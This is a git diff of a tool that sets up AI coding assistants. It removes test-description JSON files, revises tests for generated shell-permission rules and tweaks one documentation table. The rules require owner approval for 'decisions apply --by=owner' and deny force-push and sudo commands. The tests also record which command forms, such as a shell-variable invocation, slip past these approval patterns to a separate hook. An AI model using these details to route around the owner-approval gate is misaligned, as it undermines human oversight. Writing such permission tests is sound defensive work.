-      "description": "Checks that removing bkit preserves a heavily customized project's own content."
-    },
-    ".bkit/core/engine/commands/install/uninstall.test.ts": {
-      "name": "Uninstall decision tests",
-      "description": "Checks which managed files or sections are removed and which project content stays."
-    },
-    ".bkit/core/engine/commands/install/upgrade.integration.test.ts": {
-      "name": "Upgrade preservation tests",
-      "description": "Checks that upgrades report conflicts and preserve project customizations."
-    },
-    ".bkit/core/engine/commands/install/upgrade.test.ts": {
-      "name": "Upgrade comparison tests",
-      "description": "Checks how upgrades classify file differences and choose their next action."
-    },
-    ".bkit/core/engine/commands/land.test.ts": {
-      "name": "Landing retry tests",
-      "description": "Checks how landing changes handles branch movement, refused pushes and bounded retries."
-    }
-  }
-}

### floorplan/descriptions/tests.engine--2.json
diff --git a/floorplan/descriptions/tests.engine--2.json b/floorplan/descriptions/tests.engine--2.json
deleted file mode 100644
index 506ad4146..000000000
--- a/floorplan/descriptions/tests.engine--2.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/commands/launch.test.ts": {
-      "name": "Assistant launcher tests",
-      "description": "Checks that assistant launch commands load the project's environment correctly."
-    },
-    ".bkit/core/engine/commands/lib.test.ts": {
-      "name": "Command foundation tests",
-      "description": "Checks shared command flag handling, validation and execution behavior."
-    },
-    ".bkit/core/engine/commands/setup/setup.test.ts": {
-      "name": "Branch protection setup tests",
-      "description": "Checks that GitHub protection setup applies the configured required checks and safeguards."
-    },
-    ".bkit/core/engine/commands/stats.test.ts": {
-      "name": "Repository statistics tests",
-      "description": "Checks that statistics use only this repository's records and produce the expected report."
-    },
-    ".bkit/core/engine/commands/workflow/branches-lock.integration.test.ts": {
-      "name": "Branch operation locking tests",
-      "description": "Checks that branch operations coordinate through locks when using real repositories."
-    },
-    ".bkit/core/engine/commands/workflow/branches.test.ts": {
-      "name": "Branch workflow tests",
-      "description": "Checks branch selection, rebasing and workflow branch operations."
-    },
-    ".bkit/core/engine/commands/workflow/challenge.test.ts": {
-      "name": "Review findings merge tests",
-      "description": "Checks how review reports combine findings and retain the strongest unresolved severity."
-    },
-    ".bkit/core/engine/commands/workflow/completeness.test.ts": {
-      "name": "Workflow completeness tests",
-      "description": "Checks missing workflow evidence without turning the advisory into a command failure."
-    },
-    ".bkit/core/engine/commands/workflow/context-fetch.test.ts": {
-      "name": "Build evidence fetch tests",
-      "description": "Checks that fetched build evidence matches the selected run and contains complete logs."
-    },
-    ".bkit/core/engine/commands/workflow/context.test.ts": {
-      "name": "Workflow context tests",
-      "description": "Checks how workflow evidence is collected, bounded and prepared for later steps."
-    },
-    ".bkit/core/engine/commands/workflow/counters.test.ts": {
-      "name": "Attempt counter tests",
-      "description": "Checks that attempt numbers and limits stay scoped to the active run and task group."
-    },
-    ".bkit/core/engine/commands/workflow/decisions.test.ts": {
-      "name": "Owner decision tests",
-      "description": "Checks how questions, choices and owner replies are assembled for workflow decisions."
-    },
-    ".bkit/core/engine/commands/workflow/disk.test.ts": {
-      "name": "Disk cleanup command tests",
-      "description": "Checks cleanup modes, step selection, time limits and locks."
-    },
-    ".bkit/core/engine/commands/workflow/fids.test.ts": {
-      "name": "Feature identity tests",
-      "description": "Checks how feature identifiers are interpreted with the project's selected tracker."
-    },
-    ".bkit/core/engine/commands/workflow/issues.test.ts": {
-      "name": "Issue context tests",
-      "description": "Checks how issue text and comments are filtered into workflow inputs."
-    },
-    ".bkit/core/engine/commands/workflow/ledgers.test.ts": {
-      "name": "Record command tests",
-      "description": "Checks scoped recording and committing of workflow ledgers and related files."
-    },
-    ".bkit/core/engine/commands/workflow/locks.test.ts": {
-      "name": "Workflow lock tests",
-      "description": "Checks that workflow locks select one feature and the correct month of records."
-    },
-    ".bkit/core/engine/commands/workflow/plan-blocks.test.ts": {
-      "name": "Plan structure tests",
-      "description": "Checks task groups, dependency declarations and matched plan markers."
-    },
-    ".bkit/core/engine/commands/workflow/plan-versions.test.ts": {
-      "name": "Plan revision lookup tests",
-      "description": "Checks that the latest numbered plan draft is selected from the correct workflow."
-    },
-    ".bkit/core/engine/commands/workflow/plans.test.ts": {
-      "name": "Workstream plan tests",
-      "description": "Checks how planned workstreams and their requirements are extracted."
-    },
-    ".bkit/core/engine/commands/workflow/progress.integration.test.ts": {
-      "name": "Saved progress command tests",
-      "description": "Checks that progress commands respect saved attempts, grants and run evidence."
-    },
-    ".bkit/core/engine/commands/workflow/prs.test.ts": {
-      "name": "Pull request command tests",
-      "description": "Checks creation and reuse of pull requests with the required workflow records."
-    },
-    ".bkit/core/engine/commands/workflow/repo.test.ts": {
-      "name": "Repository command tests",
-      "description": "Checks repository identity and selection of the project-pinned bkit executable."
-    },
-    ".bkit/core/engine/commands/workflow/roadmap.test.ts": {
-      "name": "Roadmap generation tests",
-      "description": "Checks that current feature states become a stable, repeatable roadmap."
-    },
-    ".bkit/core/engine/commands/workflow/run-facts.test.ts": {
-      "name": "Run facts tests",
-      "description": "Checks that changed files and recorded times become accurate workflow summary facts."
-    },
-    ".bkit/core/engine/commands/workflow/runs.test.ts": {
-      "name": "Build run evidence tests",
-      "description": "Checks selection and verification of build runs against the intended workflow and revision."
-    },
-    ".bkit/core/engine/commands/workflow/runtime.test.ts": {
-      "name": "Execution environment tests",
-      "description": "Checks which workflow capabilities are available in local and hosted environments."
-    },
-    ".bkit/core/engine/commands/workflow/shared-checkout.integration.test.ts": {
-      "name": "Shared checkout preservation tests",
-      "description": "Checks that publishing a workflow's changes leaves other people's concurrent work out."
-    },
-    ".bkit/core/engine/commands/workflow/skills.test.ts": {
-      "name": "Skill retention tests",
-      "description": "Checks that pruning keeps permanent and bkit skills while removing unlisted additions."
-    },
-    ".bkit/core/engine/commands/workflow/status.test.ts": {
-      "name": "Debug evidence status tests",
-      "description": "Checks that selected debug evidence persists and attempts belong to its current generation."
-    },
-    ".bkit/core/engine/commands/workflow/step-table.test.ts": {
-      "name": "Progress table tests",
-      "description": "Checks that workflow progress tables handle task groups and repeated steps."
-    },
-    ".bkit/core/engine/commands/workflow/steps.test.ts": {
-      "name": "Workflow step completion tests",
-      "description": "Checks completion evidence, progress output and required test-round records."
-    },
-    ".bkit/core/engine/commands/workflow/summary-findings.test.ts": {
-      "name": "Verified findings tests",
-      "description": "Checks that completed work resolves a finding only after a matching passing assessment."
-    },
-    ".bkit/core/engine/commands/workflow/summary.test.ts": {
-      "name": "Workflow summary tests",
-      "description": "Checks that run records become summaries with the correct feature references."
-    },
-    ".bkit/core/engine/commands/workflow/tasks.test.ts": {
-      "name": "Plan task completion tests",
-      "description": "Checks that only the requested tasks in the correct group are marked complete."
-    },
-    ".bkit/core/engine/commands/workflow/test-blocks.test.ts": {
-      "name": "Test plan parsing tests",
-      "description": "Checks how test-plan groups and task completion markers are read."
-    },
-    ".bkit/core/engine/commands/workflow/tests-changed.test.ts": {
-      "name": "Changed-file check tests",
-      "description": "Checks how the changed file set selects the checks required for a workflow."
-    },
-    ".bkit/core/engine/commands/workflow/tests-lock.integration.test.ts": {
-      "name": "Test runner locking tests",
-      "description": "Checks that real test processes obey the shared execution lock."
-    },
-    ".bkit/core/engine/commands/workflow/tests.test.ts": {
-      "name": "Workflow test command tests",
-      "description": "Checks local test execution and acceptance of matching selected build evidence."
-    },
-    ".bkit/core/engine/commands/workflow/tracker.test.ts": {
-      "name": "Tracker routing tests",
-      "description": "Checks that issue operations target the selected tracker and correct work item."
-    }
-  }
-}

### floorplan/descriptions/tests.engine--3.json
diff --git a/floorplan/descriptions/tests.engine--3.json b/floorplan/descriptions/tests.engine--3.json
deleted file mode 100644
index 3c75fa222..000000000
--- a/floorplan/descriptions/tests.engine--3.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/commands/workflow/workflows.test.ts": {
-      "name": "Workflow lifecycle tests",
-      "description": "Checks starting and continuing workflows against their saved progress and required evidence."
-    },
-    ".bkit/core/engine/commands/workflow/worktrees.integration.test.ts": {
-      "name": "Worktree lifecycle tests",
-      "description": "Checks creation, rebasing and removal of working copies against a real remote repository."
-    },
-    ".bkit/core/engine/commands/workflow/worktrees.test.ts": {
-      "name": "Working copy selection tests",
-      "description": "Checks flags, adoption, branch choices and safe handling of local working directories."
-    },
-    ".bkit/core/engine/install/cloud-env.integration.test.ts": {
-      "name": "Cloud setup parity tests",
-      "description": "Checks that cloud setup carries matching network permissions to every supported assistant."
-    },
-    ".bkit/core/engine/install/cloud-env.test.ts": {
-      "name": "Cloud environment tests",
-      "description": "Checks how project environment settings become cloud setup instructions."
-    },
-    ".bkit/core/engine/install/context-ci-workflow.test.ts": {
-      "name": "Build evidence lookup tests",
-      "description": "Checks that installed evidence lookups use the project's selected build workflow."
-    },
-    ".bkit/core/engine/install/hosts.test.ts": {
-      "name": "Installed assistant lookup tests",
-      "description": "Checks assistant detection from installed agent folders, plugin files and hooks."
-    },
-    ".bkit/core/engine/install/managed-block.test.ts": {
-      "name": "Managed section editing tests",
-      "description": "Checks that updating a managed section preserves surrounding project text."
-    },
-    ".bkit/core/engine/install/manifest.test.ts": {
-      "name": "Installation ownership tests",
-      "description": "Checks the declared files, formats and owning modules of the installation."
-    },
-    ".bkit/core/engine/install/modules/antigravity.test.ts": {
-      "name": "Antigravity setup tests",
-      "description": "Checks generation of the Antigravity plugin, instructions, skills and hooks."
-    },
-    ".bkit/core/engine/install/modules/claude.integration.test.ts": {
-      "name": "Claude settings preservation tests",
-      "description": "Checks that Claude setup keeps project-owned settings while updating bkit's managed content."
-    },
-    ".bkit/core/engine/install/modules/claude.test.ts": {
-      "name": "Claude permission tests",
-      "description": "Checks how installation records and updates generated Claude command permissions."
-    },
-    ".bkit/core/engine/install/modules/cloud.integration.test.ts": {
-      "name": "Cloud module adoption tests",
-      "description": "Checks that cloud setup provides advice while preserving adopted project files."
-    },
-    ".bkit/core/engine/install/modules/core.integration.test.ts": {
-      "name": "Core installation preservation tests",
-      "description": "Checks shared documents, package scripts and managed sections through real installation writes."
-    },
-    ".bkit/core/engine/install/modules/core.test.ts": {
-      "name": "Core installation helper tests",
-      "description": "Checks initial setup advice and detection of script names needing attention."
-    },
-    ".bkit/core/engine/install/modules/index.integration.test.ts": {
-      "name": "Module selection tests",
-      "description": "Checks that installing selected modules writes only their owned files and preserves adopted templates."
-    },
-    ".bkit/core/engine/install/modules/opencode.integration.test.ts": {
-      "name": "OpenCode installation tests",
-      "description": "Checks OpenCode instructions, settings and safety hooks through real installation writes."
-    },
-    ".bkit/core/engine/install/modules/opencode.test.ts": {
-      "name": "OpenCode provider drift tests",
-      "description": "Checks that workflow model and credential settings match the installed OpenCode provider."
-    },
-    ".bkit/core/engine/install/modules/v6-fixtures.test.ts": {
-      "name": "Historical fixture integrity tests",
-      "description": "Checks that upgrade samples retain the exact bytes shipped by the referenced release."
-    },
-    ".bkit/core/engine/install/network-allowlist.test.ts": {
-      "name": "Network permission writing tests",
-      "description": "Checks repeatable generation and preview of allowed network destinations."
-    },
-    ".bkit/core/engine/install/payload-links.integration.test.ts": {
-      "name": "Installed source link tests",
-      "description": "Checks that installation links to its packaged sources without replacing real project directories."
-    },
-    ".bkit/core/engine/install/payload-links.test.ts": {
-      "name": "Source link helper tests",
-      "description": "Checks relative source links and the platform fallback when directory links are unavailable."
-    },
-    ".bkit/core/engine/install/placeholders.integration.test.ts": {
-      "name": "Repository token resolution tests",
-      "description": "Checks repository identity replacement against real Git remote addresses."
-    },
-    ".bkit/core/engine/install/placeholders.test.ts": {
-      "name": "Project token replacement tests",
-      "description": "Checks how project names, branches and other installation tokens are resolved."
-    },
-    ".bkit/core/engine/install/template-copies.integration.test.ts": {
-      "name": "Template copying tests",
-      "description": "Checks that starter templates are copied unchanged and updated repeatably."
-    },
-    ".bkit/core/engine/install/template-copies.test.ts": {
-      "name": "Template source lookup tests",
-      "description": "Checks that template copying reads from the correct packaged source location."
-    },
-    ".bkit/core/engine/install/template-notes.test.ts": {
-      "name": "Template note migration tests",
-      "description": "Checks that only exact retired template notes are removed while custom text is preserved."
-    },
-    ".bkit/core/engine/install/version-file.integration.test.ts": {
-      "name": "Saved installation version tests",
-      "description": "Checks version reading and removal of obsolete file hashes after upgrades."
-    },
-    ".bkit/core/engine/install/version-file.test.ts": {
-      "name": "Installation version format tests",
-      "description": "Checks the saved version structure and managed-file tracking fields."
-    },
-    ".bkit/core/engine/install/write.integration.test.ts": {
-      "name": "Settings merge preservation tests",
-      "description": "Checks that managed settings merge without removing the project's own hooks."
-    },
-    ".bkit/core/engine/install/write.test.ts": {
-      "name": "Managed file writer tests",
-      "description": "Checks repeatable file writes, token replacement and preservation of project-owned content."
-    },
-    ".bkit/core/engine/ledgers/clamp-log.test.ts": {
-      "name": "Bounded log record tests",
-      "description": "Checks where shortened-log records are stored and that reading leaves them intact."
-    },
-    ".bkit/core/engine/ledgers/compact.test.ts": {
-      "name": "Record compaction tests",
-      "description": "Checks that shortening record history preserves its current meaning, age and recurrence."
-    },
-    ".bkit/core/engine/ledgers/journal.integration.test.ts": {
-      "name": "Command journal boundary tests",
-      "description": "Checks command journaling against real working copies and filesystem boundaries."
-    },
-    ".bkit/core/engine/ledgers/journal.test.ts": {
-      "name": "Command journal rule tests",
-      "description": "Checks which command outcomes become friction records and how their identity is built."
-    },
-    ".bkit/core/engine/ledgers/migrate.test.ts": {
-      "name": "Record format migration tests",
-      "description": "Checks repeatable conversion of older records while preserving unrecognized content."
-    },
-    ".bkit/core/engine/ledgers/status.test.ts": {
-      "name": "Progress record tests",
-      "description": "Checks valid evidence selections and reconstruction of workflow runs from recorded events."
-    },
-    ".bkit/core/engine/ledgers/telemetry.test.ts": {
-      "name": "Workflow measurement format tests",
-      "description": "Checks validation, normalization and aggregation of workflow measurement records."
-    },
-    ".bkit/core/engine/render/hosts.test.ts": {
-      "name": "Assistant format rendering tests",
-      "description": "Checks assistant-specific instruction fields, model settings and generated file formats."
-    },
-    ".bkit/core/engine/render/models.test.ts": {
-      "name": "Model selection tests",
-      "description": "Checks model lookup, project overrides and reasoning-effort mappings."
-    }
-  }
-}

### .bkit/core/engine/install/shell-permissions.test.ts
diff --git a/.bkit/core/engine/install/shell-permissions.test.ts b/.bkit/core/engine/install/shell-permissions.test.ts
index eaac56767..099889ef1 100644
--- a/.bkit/core/engine/install/shell-permissions.test.ts
+++ b/.bkit/core/engine/install/shell-permissions.test.ts
@@ -17,6 +17,8 @@ interface ShellPermissionsModule {
   verifyShellPermissionParity: (opts?: {
     /** Extra entries per host: Claude `Bash(...)`, OpenCode glob, Codex `prefix_rule(...)` text, Cursor `Shell(...)`. */
     extra?: Partial<Record<ParityHost, string[]>>;
+    /** Extra `ask` entries per host (Claude `Bash(...)`, OpenCode glob), to prove an ask row that matches a command the guard leaves silent is reported. */
+    extraAsk?: Partial<Record<"claude" | "opencode", string[]>>;
     /** Row ids removed from a host's hook-only set, to prove an unlisted row is reported. */
     dropHookOnly?: Partial<Record<ParityHost, string[]>>;
     /** Row ids whose emitted entries are removed from a host's built output, to prove coverage reads that output. */
@@ -177,18 +179,6 @@ function readSharedOpencodeBash(): Record<string, string> {
   return parsed.permission.bash;
 }
 
-/** The Claude `permissions.ask` rows for `bkit decisions apply --by=owner`: four shapes per flag spelling. */
-const OWNER_ASK_ROWS = [
-  "Bash(*decisions apply --by=owner)",
-  "Bash(*decisions apply --by=owner *)",
-  "Bash(*decisions apply * --by=owner)",
-  "Bash(*decisions apply * --by=owner *)",
-  "Bash(*decisions apply --by owner)",
-  "Bash(*decisions apply --by owner *)",
-  "Bash(*decisions apply * --by owner)",
-  "Bash(*decisions apply * --by owner *)",
-];
-
 /** Every CLI form of an owner answer: bare, path, `cli.js`, a shell variable, both flag spellings. */
 const OWNER_APPLY_COMMANDS = [
   "bkit decisions apply --by=owner",
@@ -211,6 +201,55 @@ const NON_OWNER_APPLY_COMMANDS = [
   "bkit decisions list",
 ];
 
+/**
+ * The anchored owner-answer ask rows: each Claude row and OpenCode glob starts with a bkit
+ * program form (never a bare `*`) and ends in one of the four flag shapes of either spelling.
+ */
+const ANCHORED_OWNER_ASK_ROW = /^Bash\((?!\*)[^)]*decisions apply (?:\* )?--by[= ]owner(?: \*)?\)$/;
+const ANCHORED_OWNER_ASK_GLOB = /^(?!\*)[^]*decisions apply (?:\* )?--by[= ]owner(?: \*)?$/;
+
+/** The rows a bare `bkit` program word gets: four shapes per flag spelling. */
+const BARE_OWNER_ASK_ROWS = [
+  "Bash(bkit decisions apply --by=owner)",
+  "Bash(bkit decisions apply --by=owner *)",
+  "Bash(bkit decisions apply * --by=owner)",
+  "Bash(bkit decisions apply * --by=owner *)",
+  "Bash(bkit decisions apply --by owner)",
+  "Bash(bkit decisions apply --by owner *)",
+  "Bash(bkit decisions apply * --by owner)",
+  "Bash(bkit decisions apply * --by owner *)",
+];
+
+/** The bkit program forms that still get an owner-answer ask, in both flag spellings and after `cd … &&`. */
+const ANCHORED_ASK_PROGRAMS = [
+  "bkit",
+  "./node_modules/.bin/bkit",
+  "/repo/node_modules/.bin/bkit",
+  '"/repo/node_modules/.bin/bkit"',
+  "node /repo/node_modules/@cbartens/bkit/dist/cli.js",
+  "node --import tsx /repo/.bkit/core/engine/cli.ts",
+  "pnpm bkit",
+  "pnpm exec bkit",
+  "npx bkit",
+];
+const ANCHORED_ASK_COMMANDS = ANCHORED_ASK_PROGRAMS.flatMap((program) =>
+  [
+    `${program} decisions apply --by=owner`,
+    `${program} decisions apply --file=d.md --by=owner --answer=Q1=A`,
+    `${program} decisions apply --file=d.md --by owner --answer=Q1=A`,
+    `${program} decisions apply --file=d.md --answer=Q1=A --by=owner`,
+  ].flatMap((command) => [command, `cd /repo && ${command}`]),
+);
+
+/** Commands that only quote the owner-answer phrase in another program's arguments (probe data, never run). */
+const QUOTE_ONLY_COMMANDS = [
+  'echo "note bkit decisions apply --by=owner here" >> tmp/probe.md',
+  'echo "note bkit decisions apply --file=d.md --by owner here" >> tmp/probe.md',
+  'git commit --allow-empty -m "docs: bkit decisions apply --by=owner needs the owner"',
+  'gh issue comment 1234 --body "run bkit decisions apply --by=owner --file=d.md"',
+  "printf '%s\\n' \"bkit decisions apply --by=owner --file=d.md\" >> tmp/probe.md",
+];
+
 /** The Codex rules of `text` whose decision is `prompt`. */
 function codexPromptRules(text: string): Record<string, StarlarkValue>[] {
   return parseCodexRules(text).filter((rule) => rule.decision === "prompt");
@@ -232,7 +271,9 @@ describe("shell-permissions", () => {
     const perms = await loadShellPerms();
     const claude = perms.buildClaudeShellPermissions();
     expect(claude.deny.length).toBeGreaterThan(0);
-    expect([...rowsOf(claude.ask)].sort()).toEqual([...OWNER_ASK_ROWS].sort());
+    const ownRows = rowsOf(claude.ask);
+    for (const row of BARE_OWNER_ASK_ROWS) expect(ownRows, row).toContain(row);
+    for (const row of ownRows) expect(row, `own ask row ${row}`).toMatch(ANCHORED_OWNER_ASK_ROW);
 
     const renderedClaude = JSON.parse(perms.renderClaudeSettingsJson()) as {
       permissions: { deny: string[]; ask?: string[] };
@@ -850,11 +891,16 @@ it("shell-permissions › the generated Claude deny list holds only hard-tier co
 it("the generated permissions carry only the --by=owner ask rows and OpenCode bash holds deny globs plus the --by=owner ask globs", async () => {
   const perms = await loadShellPerms();
   const claude = perms.buildClaudeShellPermissions();
-  expect([...rowsOf(claude.ask)].sort()).toEqual([...OWNER_ASK_ROWS].sort());
   const rendered = JSON.parse(perms.renderClaudeSettingsJson()) as {
     permissions: { ask?: string[] };
   };
-  expect([...rowsOf(rendered.permissions.ask)].sort()).toEqual([...OWNER_ASK_ROWS].sort());
+  for (const rows of [rowsOf(claude.ask), rowsOf(rendered.permissions.ask)]) {
+    expect(rows.length).toBeGreaterThan(0);
+    expect(new Set(rows).size).toBe(rows.length);
+    for (const row of BARE_OWNER_ASK_ROWS) expect(rows, row).toContain(row);
+    for (const row of rows) expect(row, `own ask row ${row}`).toMatch(ANCHORED_OWNER_ASK_ROW);
+  }
+  expect([...rowsOf(rendered.permissions.ask)].sort()).toEqual([...rowsOf(claude.ask)].sort());
 
   const opencodeBash = perms.buildOpencodeShellPermissions();
   expect(Object.keys(opencodeBash)).not.toContain("curl *");
@@ -863,7 +909,8 @@ it("the generated permissions carry only the --by=owner ask rows and OpenCode ba
   const askGlobs = effects.filter(([, effect]) => effect === "ask").map(([glob]) => glob);
   expect(askGlobs.length).toBeGreaterThan(0);
   for (const glob of askGlobs) {
-    expect(glob, `OpenCode ask glob ${glob}`).toMatch(/decisions apply .*--by[= ]owner/);
+    expect(glob, `OpenCode ask glob ${glob}`).toMatch(ANCHORED_OWNER_ASK_GLOB);
+    expect(glob.startsWith("*"), `OpenCode ask glob ${glob} starts with a bare *`).toBe(false);
   }
   expect(
     effects.filter(([, effect]) => effect !== "ask").every(([, effect]) => effect === "deny"),
@@ -876,11 +923,9 @@ it("the generated permissions carry only the --by=owner ask rows and OpenCode ba
   expect(lastAsk).toBeLessThan(firstDeny);
   expect(evaluateOpencodeBash(opencodeBash, "bkit decisions apply --by=owner")).toBe("ask");
   expect(evaluateOpencodeBash(opencodeBash, "sudo bkit decisions apply --by=owner")).toBe("deny");
-  // bkit's own Claude ask rows keep the shape `bkit check` leaves out of the repo's ask rules
+  // bkit's own Claude ask rows start with a bkit program form, never a bare `*`
   for (const row of rowsOf(claude.ask)) {
-    expect(row, `own ask row ${row}`).toMatch(
-      /^Bash\(\*decisions apply (?:\* )?--by[= ]owner(?: \*)?\)$/,
-    );
+    expect(row, `own ask row ${row}`).toMatch(ANCHORED_OWNER_ASK_ROW);
   }
   expect(perms.verifyShellPermissionParity()).toEqual([]);
 });
@@ -888,10 +933,16 @@ it("the generated permissions carry only the --by=owner ask rows and OpenCode ba
 it("writes the decisions apply --by=owner ask row for every CLI form", async () => {
   const perms = await loadShellPerms();
   const claude = perms.buildClaudeShellPermissions();
-  expect([...rowsOf(claude.ask)].sort()).toEqual([...OWNER_ASK_ROWS].sort());
-  for (const cmd of OWNER_APPLY_COMMANDS) {
+  const ownRows = rowsOf(claude.ask);
+  for (const row of BARE_OWNER_ASK_ROWS) expect(ownRows, row).toContain(row);
+  for (const row of ownRows) expect(row, `own ask row ${row}`).toMatch(ANCHORED_OWNER_ASK_ROW);
+  // the rows the generator owns are anchored: a path, `cli.js` or bare form asks, `"$B"` is left to the hook
+  for (const cmd of OWNER_APPLY_COMMANDS.filter((c) => !c.startsWith('"$B"'))) {
     expect(evaluateClaudeBash(claude, cmd), `claude: ${cmd}`).toBe("ask");
   }
+  expect(
+    evaluateClaudeBash(claude, '"$B" decisions apply --file=d.md --by=owner --answer=Q1=A'),
+  ).toBe("allow");
   for (const cmd of NON_OWNER_APPLY_COMMANDS) {
     expect(evaluateClaudeBash(claude, cmd), `claude: ${cmd}`).toBe("allow");
   }
@@ -905,9 +956,9 @@ it("writes the decisions apply --by=owner ask row for every CLI form", async ()
   };
   const askRows = rowsOf(rendered.permissions.ask);
   expect(askRows).toContain("WebFetch(domain:example.com)");
-  for (const row of OWNER_ASK_ROWS) expect(askRows, row).toContain(row);
-  expect(askRows.filter((row) => row === OWNER_ASK_ROWS[0])).toHaveLength(1);
-  for (const cmd of OWNER_APPLY_COMMANDS) {
+  for (const row of ownRows) expect(askRows, row).toContain(row);
+  expect(askRows.filter((row) => row === BARE_OWNER_ASK_ROWS[0])).toHaveLength(1);
+  for (const cmd of OWNER_APPLY_COMMANDS.filter((c) => !c.startsWith('"$B"'))) {
     expect(evaluateClaudeBash(rendered.permissions, cmd), `rendered: ${cmd}`).toBe("ask");
   }
   // rendering twice does not duplicate a row
@@ -954,15 +1005,70 @@ it("writes a prompt prefix rule for Codex and an ask glob for OpenCode for decis
   expect(perms.evaluateCodexShellVerdict(text, "git push --force origin HEAD")).toBe("deny");
 
   const opencodeBash = perms.buildOpencodeShellPermissions();
-  for (const cmd of OWNER_APPLY_COMMANDS) {
+  // the ask globs start with a bkit program form; the `"$B"` variable form is left to the guard hook
+  for (const cmd of OWNER_APPLY_COMMANDS.filter((c) => !c.startsWith('"$B"'))) {
     expect(evaluateOpencodeBash(opencodeBash, cmd), `opencode: ${cmd}`).toBe("ask");
   }
+  for (const cmd of OWNER_APPLY_COMMANDS.filter((c) => c.startsWith('"$B"'))) {
+    expect(evaluateOpencodeBash(opencodeBash, cmd), `opencode: ${cmd}`).toBe("allow");
+  }
   for (const cmd of NON_OWNER_APPLY_COMMANDS) {
     expect(evaluateOpencodeBash(opencodeBash, cmd), `opencode: ${cmd}`).toBe("allow");
   }
   expect(evaluateOpencodeBash(opencodeBash, "git push --force origin dev")).toBe("deny");
 });
 
+it("the owner-answer ask rows ask for the bkit program forms and leave a command that only quotes the owner-answer phrase alone", async () => {
+  const perms = await loadShellPerms();
+  const claude = perms.buildClaudeShellPermissions();
+  const opencodeBash = perms.buildOpencodeShellPermissions();
+  const rendered = JSON.parse(perms.renderClaudeSettingsJson()) as {
+    permissions: { deny: string[]; ask?: string[] };
+  };
+  // no row or glob starts with a bare `*`
+  for (const row of rowsOf(claude.ask)) expect(row, row).toMatch(ANCHORED_OWNER_ASK_ROW);
+  const askGlobs = Object.entries(opencodeBash)
+    .filter(([, effect]) => effect === "ask")
+    .map(([glob]) => glob);
+  expect(askGlobs.length).toBeGreaterThan(0);
+  for (const glob of askGlobs) expect(glob.startsWith("*"), `ask glob ${glob}`).toBe(false);
+  // the bkit program forms still ask, on both hosts
+  for (const cmd of ANCHORED_ASK_COMMANDS) {
+    expect(evaluateClaudeBash(claude, cmd), `claude: ${cmd}`).toBe("ask");
+    expect(evaluateClaudeBash(rendered.permissions, cmd), `rendered: ${cmd}`).toBe("ask");
+    expect(evaluateOpencodeBash(opencodeBash, cmd), `opencode: ${cmd}`).toBe("ask");
+  }
+  // a command that only quotes the phrase in another program's arguments gets no ask
+  for (const cmd of QUOTE_ONLY_COMMANDS) {
+    expect(evaluateClaudeBash(claude, cmd), `claude: ${cmd}`).toBe("allow");
+    expect(evaluateClaudeBash(rendered.permissions, cmd), `rendered: ${cmd}`).toBe("allow");
+    expect(evaluateOpencodeBash(opencodeBash, cmd), `opencode: ${cmd}`).toBe("allow");
+  }
+  // the deny globs still win: every ask glob comes before the first deny glob
+  const effectOrder = Object.values(opencodeBash);
+  expect(effectOrder.lastIndexOf("ask")).toBeLessThan(effectOrder.indexOf("deny"));
+  expect(evaluateOpencodeBash(opencodeBash, "sudo bkit decisions apply --by=owner")).toBe("deny");
+  expect(perms.verifyShellPermissionParity()).toEqual([]);
+});
+
+it("verifyShellPermissionParity reports an ask row that matches a command the guard leaves silent", async () => {
+  const perms = await loadShellPerms();
+  // the anchored rows report nothing
+  expect(perms.verifyShellPermissionParity()).toEqual([]);
+  // an owner-answer ask glob that starts with a bare `*` also asks for a command that only
+  // quotes the phrase, which the guard leaves silent
+  const findings = perms.verifyShellPermissionParity({
+    extraAsk: {
+      claude: ["Bash(*decisions apply --by=owner *)"],
+      opencode: ["*decisions apply --by=owner *"],
+    },
+  });
+  expect(findings.length).toBeGreaterThan(0);
+  expect(findings.join("\n")).toMatch(/claude/);
+  expect(findings.join("\n")).toMatch(/opencode/);
+  expect(findings.join("\n")).toMatch(/echo|git commit|gh issue comment|printf/);
+});
+
 describe("shell-permissions — OpenCode --by=owner ask globs against deny globs", () => {
   it("the rendered OpenCode config denies sudo bkit decisions apply --by=owner", async () => {
     const perms = await loadShellPerms();

### .bkit/core/.bkit/providers.md
diff --git a/.bkit/core/.bkit/providers.md b/.bkit/core/.bkit/providers.md
index 86fcee1ef..608e1c01c 100644
--- a/.bkit/core/.bkit/providers.md
+++ b/.bkit/core/.bkit/providers.md
@@ -26,7 +26,7 @@
 | Cursor | derived | `.cursor/agents/` | `.cursor/commands/` | `.cursor/settings.json` + `.cursor/environment.json` + `.cursor/Dockerfile` (templates, `.bkit/templates.md`) | `.cursor/hooks/` (registered in `.cursor/hooks.json`) | `bkit install --cursor` |
 | OpenCode | additive (opt-in) | `.opencode/agents/` | `.opencode/commands/` | `.opencode/opencode.json` | `.opencode/plugin/bkit-gateguard.js` + `.opencode/plugin/bkit-guardrails.js` + `.opencode/plugin/bkit-readguard.js` + `.opencode/plugin/bkit-rules.js` (tool execute hooks) | `bkit install --opencode=<provider>` |
 
-**Two axes — host != provider.** A **host** is the program that reads what bkit writes, and its dir identifies it (`.claude/`, `.codex/`, `.cursor/`, `.opencode/`, `.agents/plugins/bkit/` for Antigravity). A **provider** is the gateway the tokens are bought through. Model IDs differ per provider, so `prompts.md` § Models has one column per provider, and a shared provider gets one column, never two. Thinking depth differs per host, because the host's config format sets the field name and the ladder (`effort:` on claude / cursor, a `variant:` field on OpenCode, `model_reasoning_effort` on codex), so § Effort has one column per host. Neither table grows as hosts x providers.
+**Two axes — host != provider.** A **host** is the program that reads what bkit writes, and its dir identifies it (`.claude/`, `.codex/`, `.cursor/`, `.opencode/`, `.agents/plugins/bkit/` for Antigravity). A **provider** is the gateway the tokens are bought through. Model IDs differ per provider, so `prompts.md` § Models has one column per provider, and a shared provider gets one column, never two. Thinking depth differs per host, because the host's config format sets the field name and the ladder (`effort:` on claude, the model-ID suffix on cursor, a `variant:` field on OpenCode, `model_reasoning_effort` on codex), so § Effort has one column per host. Neither table grows as hosts x providers.
 
 **Spend order: subscriptions first, metered overflow second.**
 
@@ -55,7 +55,7 @@ A host with a subscription has a pinned provider and a flag that takes no value
